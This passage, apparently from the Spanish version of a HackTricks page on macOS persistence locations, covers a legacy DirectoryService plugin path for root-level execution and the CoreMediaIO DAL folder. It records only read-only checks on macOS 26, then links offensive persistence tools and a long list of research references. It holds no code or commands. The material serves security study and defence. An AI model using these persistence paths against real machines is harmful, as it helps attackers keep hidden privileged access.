Observación de solo lectura en macOS 26: existe `/Library/CoreMediaIO/Plug-Ins/DAL` y pertenece a root. No se verificó la compatibilidad heredada ni la carga en ningún cliente.

### <span class="translation-source-anchor" id="directory-service-plugins"></span>Complementos de Directory Service

Análisis: [https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)<sup>[[53]](#references)</sup>

- **Mecanismo heredado y condicional:** Requiere permisos de root para instalarlo y que el complemento esté realmente configurado y cargado. La API de complementos de DirectoryService está obsoleta; consulta la configuración de Open Directory del Mac de destino antes de considerar esto un activador durante el arranque.

#### <span class="translation-source-anchor" id="location-46"></span>Ubicación

- **`/Library/DirectoryServices/PlugIns/*.dsplug`**
  - Se requieren permisos de root
  - **Activador:** `dspluginhelperd` carga un complemento configurado que cumpla los requisitos cuando Open Directory lo necesita. La [guía de ejecución de complementos de Apple](https://developer.apple.com/library/archive/documentation/Networking/Conceptual/Open_Dir_Plugin/RuntimeEnviornment/RuntimeEnviornment.html) indica que los complementos no configurados para el inicio pueden cargarse de forma diferida cuando se abre su nodo.

#### <span class="translation-source-anchor" id="description--exploitation-32"></span>Descripción y explotación

`dspluginhelperd` admite paquetes de complementos heredados de DirectoryService. Un complemento malicioso puede constituir una vía de ejecución con privilegios cuando se acepta y activa el complemento heredado, distinta de PAM y de los complementos de autorización. La presencia del directorio no demuestra que un complemento recién creado vaya a ejecutarse en el siguiente arranque. Los manuales locales de Apple `dspluginhelperd(8)` y `opendirectoryd(8)` en macOS 26.5 todavía incluyen el servicio auxiliar y esta vía heredada.<sup>[[53]](#references)</sup>

Observación de solo lectura en macOS 26: existen `/Library/DirectoryServices/PlugIns` y `/usr/libexec/dspluginhelperd`. Durante esta prueba no se instaló, configuró ni cargó ningún complemento.

## <span class="translation-source-anchor" id="persistence-techniques-and-tools"></span>Técnicas y herramientas de persistencia

- [https://github.com/cedowens/Persistent-Swift](https://github.com/cedowens/Persistent-Swift)
- [https://github.com/D00MFist/PersistentJXA](https://github.com/D00MFist/PersistentJXA)

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [2025, el año del infostealer](https://www.pentestpartners.com/security-blog/2025-the-year-of-the-infostealer/)
- [2] [Más allá de los buenos y viejos LaunchAgents - 1 - archivos de inicio del shell](https://theevilbit.github.io/beyond/beyond_0001/)
- [3] [Más allá de los buenos y viejos LaunchAgents - 18 - X11 y XQuartz](https://theevilbit.github.io/beyond/beyond_0018/)
- [4] [Más allá de los buenos y viejos LaunchAgents - 21 - aplicaciones reabiertas](https://theevilbit.github.io/beyond/beyond_0021/)
- [5] [Más allá de los buenos y viejos LaunchAgents - 20 - preferencias de Terminal](https://theevilbit.github.io/beyond/beyond_0020/)
- [6] [Más allá de los buenos y viejos LaunchAgents - 13 - complementos de audio](https://theevilbit.github.io/beyond/beyond_0013/)
- [7] [Complementos de Audio Unit (SpecterOps)](https://posts.specterops.io/audio-unit-plug-ins-896d3434a882)
- [8] [Más allá de los buenos y viejos LaunchAgents - 12 - Complementos de QuickLook](https://theevilbit.github.io/beyond/beyond_0012/)
- [9] [Más allá de los buenos y viejos LaunchAgents - 22 - LoginHook y LogoutHook](https://theevilbit.github.io/beyond/beyond_0022/)
- [10] [Más allá de los buenos y viejos LaunchAgents - 4 - tareas cron](https://theevilbit.github.io/beyond/beyond_0004/)
- [11] [Más allá de los buenos y viejos LaunchAgents - 2 - Inicio de iTerm2](https://theevilbit.github.io/beyond/beyond_0002/)
- [12] [Más allá de los buenos y viejos LaunchAgents - 7 - complementos de xbar](https://theevilbit.github.io/beyond/beyond_0007/)
- [13] [Más allá de los buenos y viejos LaunchAgents - 8 - Hammerspoon](https://theevilbit.github.io/beyond/beyond_0008/)
- [14] [Más allá de los buenos y viejos LaunchAgents - 6 - SSHRC](https://theevilbit.github.io/beyond/beyond_0006/)
- [15] [Más allá de los buenos y viejos LaunchAgents - 3 - Elementos de inicio de sesión](https://theevilbit.github.io/beyond/beyond_0003/)
- [16] [Más allá de los buenos y viejos LaunchAgents - 14 - atrun](https://theevilbit.github.io/beyond/beyond_0014/)
- [17] [Más allá de los buenos y viejos LaunchAgents - 24 - Acciones de carpeta](https://theevilbit.github.io/beyond/beyond_0024/)
- [18] [Acciones de carpeta para la persistencia en macOS (SpecterOps)](https://posts.specterops.io/folder-actions-for-persistence-on-macos-8923f222343d)
- [19] [Más allá de los buenos y viejos LaunchAgents - 27 - Accesos directos del Dock](https://theevilbit.github.io/beyond/beyond_0027/)
- [20] [Más allá de los buenos y viejos LaunchAgents - 17 - Selectores de color](https://theevilbit.github.io/beyond/beyond_0017/)
- [21] [Más allá de los buenos y viejos LaunchAgents - 26 - Complementos de sincronización de Finder](https://theevilbit.github.io/beyond/beyond_0026/)
- [22] [Análisis de la persistencia de «Mac File Opener» (Objective-See)](https://objective-see.org/blog/blog_0x11.html)
- [23] [Más allá de los buenos y viejos LaunchAgents - 16 - Protector de pantalla](https://theevilbit.github.io/beyond/beyond_0016/)
- [24] [Cómo conservar el acceso: protectores de pantalla para la persistencia en macOS (SpecterOps)](https://posts.specterops.io/saving-your-access-d562bf5bf90b)
- [25] [Más allá de los buenos y viejos LaunchAgents - 11 - Importadores de Spotlight](https://theevilbit.github.io/beyond/beyond_0011/)
- [26] [Más allá de los buenos y viejos LaunchAgents - 9 - Panel de preferencias](https://theevilbit.github.io/beyond/beyond_0009/)
- [27] [Más allá de los buenos y viejos LaunchAgents - 19 - Scripts periódicos](https://theevilbit.github.io/beyond/beyond_0019/)
- [28] [Más allá de los buenos y viejos LaunchAgents - 5 - Módulos de autenticación conectables (PAM)](https://theevilbit.github.io/beyond/beyond_0005/)
- [29] [Más allá de los buenos y viejos LaunchAgents - 28 - Complementos de autorización](https://theevilbit.github.io/beyond/beyond_0028/)
- [30] [Robo persistente de credenciales mediante complementos de autorización (SpecterOps)](https://posts.specterops.io/persistent-credential-theft-with-authorization-plugins-d17b34719d65)
- [31] [Más allá de los buenos y antiguos LaunchAgents - 30 - El archivo de configuración man - man.conf](https://theevilbit.github.io/beyond/beyond_0030/)
- [32] [Más allá de los buenos y antiguos LaunchAgents - 25 - Módulos de Apache2](https://theevilbit.github.io/beyond/beyond_0025/)
- [33] [Más allá de los buenos y antiguos LaunchAgents - 31 - Marco de auditoría BSM](https://theevilbit.github.io/beyond/beyond_0031/)
- [34] [Más allá de los buenos y antiguos LaunchAgents - 23 - emond, el daemon Event Monitor](https://theevilbit.github.io/beyond/beyond_0023/)
- [35] [Más allá de los buenos y antiguos LaunchAgents - 29 - amstoold](https://theevilbit.github.io/beyond/beyond_0029/)
- [36] [Más allá de los buenos y antiguos LaunchAgents - 15 - xsanctl](https://theevilbit.github.io/beyond/beyond_0015/)
- [37] [Más allá de los buenos y antiguos LaunchAgents - 10 - Archivos de scripts de aplicaciones](https://theevilbit.github.io/beyond/beyond_0010/)
- [38] [Más allá de los buenos y antiguos LaunchAgents - 32 - Complementos de mosaicos del Dock](https://theevilbit.github.io/beyond/beyond_0032/)
- [39] [Más allá de los buenos y antiguos LaunchAgents - 33 - Widgets](https://theevilbit.github.io/beyond/beyond_0033/)
- [40] [Más allá de los buenos y antiguos LaunchAgents - 34 - Tareas de arranque de launchd](https://theevilbit.github.io/beyond/beyond_0034/)
- [41] [Más allá de los buenos y antiguos LaunchAgents - 35 - Persistir mediante la NVRAM (apple-trusted-trampoline)](https://theevilbit.github.io/beyond/beyond_0035/)
- [42] [Uso del correo electrónico para la persistencia en OS X (n00py)](https://www.n00py.io/2016/10/using-email-for-persistence-on-os-x/)
- [43] [Modificación sospechosa de un plist de reglas de Apple Mail (Elastic)](https://www.elastic.co/guide/en/security/current/suspicious-apple-mail-rule-plist-modification.html)
- [44] [Perfiles maliciosos: una de las amenazas más graves para los Mac (Jamf)](https://www.jamf.com/blog/malicious-profiles-come/)
- [45] [El arte del malware para Mac, vol. 1 - cap. 0x2 Persistencia (dyld)](https://taomm.org/PDFs/vol1/CH%200x02%20Persistence.pdf)
- [46] [Análisis de CVE-2024-44243, una elusión de SIP de macOS mediante extensiones del kernel (Microsoft)](https://www.microsoft.com/en-us/security/blog/2025/01/13/analyzing-cve-2024-44243-a-macos-system-integrity-protection-bypass-through-kernel-extensions/)
- [47] [RCE y exfiltración de tokens de API mediante archivos de proyecto de Claude Code (CVE-2025-59536, Check Point)](https://research.checkpoint.com/2026/rce-and-api-token-exfiltration-through-claude-code-project-files-cve-2025-59536/)
- [48] [Nueva vulnerabilidad en GitHub Copilot y Cursor: puerta trasera en el archivo de reglas (Pillar Security)](https://www.pillar.security/blog/new-vulnerability-in-github-copilot-and-cursor-how-hackers-can-weaponize-code-agents)
- [49] [Chrome: métodos de instalación alternativos (extensiones externas)](https://developer.chrome.com/docs/extensions/how-to/distribute/install-extensions)
- [50] [Eliminar ExtensionInstallForcelist en Chrome para Mac (macsecurity.net)](https://macsecurity.net/view/492-extensioninstallforcelist-chrome-policy-mac)
- [51] [Sobre la escritura de complementos de sudo (sigma-star)](https://blog.sigma-star.io/2025/07/on-writing-sudo-plugins/)
- [52] [Explotación remota de Mac mediante esquemas de URL personalizados (Objective-See)](https://objective-see.org/blog/blog_0x38.html)
- [53] [Dos trucos de persistencia de macOS que abusan de complementos (codecolorist)](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)
- [54] [Ejemplo mínimo de CoreMediaIO DAL (johnboiles)](https://github.com/johnboiles/coremediaio-dal-minimal-example)
- [55] [Sploitlight: análisis de una vulnerabilidad de TCC de macOS basada en Spotlight (Microsoft)](https://www.microsoft.com/en-us/security/blog/2025/07/28/sploitlight-analyzing-a-spotlight-based-macos-tcc-vulnerability/)
- [56] [Documentación del módulo `site` de Python (.pth / usercustomize / sitecustomize)](https://docs.python.org/3/library/site.html)
- [57] [De Spotlight a Apple Intelligence: aprovechar un 0day para robar los datos que alimentan la IA de macOS](https://objective-see.org/blog/blog_0x81.html)
- [58] [PEP 829: archivos de configuración de inicio de paquetes](https://peps.python.org/pep-0829/)
- [59] [Documentación de `site` de Python 3.15: puntos de entrada durante el inicio](https://docs.python.org/3.15/library/site.html)
- [60] [autorun-audit: PEP 829 y archivos `.start`](https://github.com/ag3ntsc4rn/autorun-audit)

{{#include ../banners/hacktricks-training.md}}
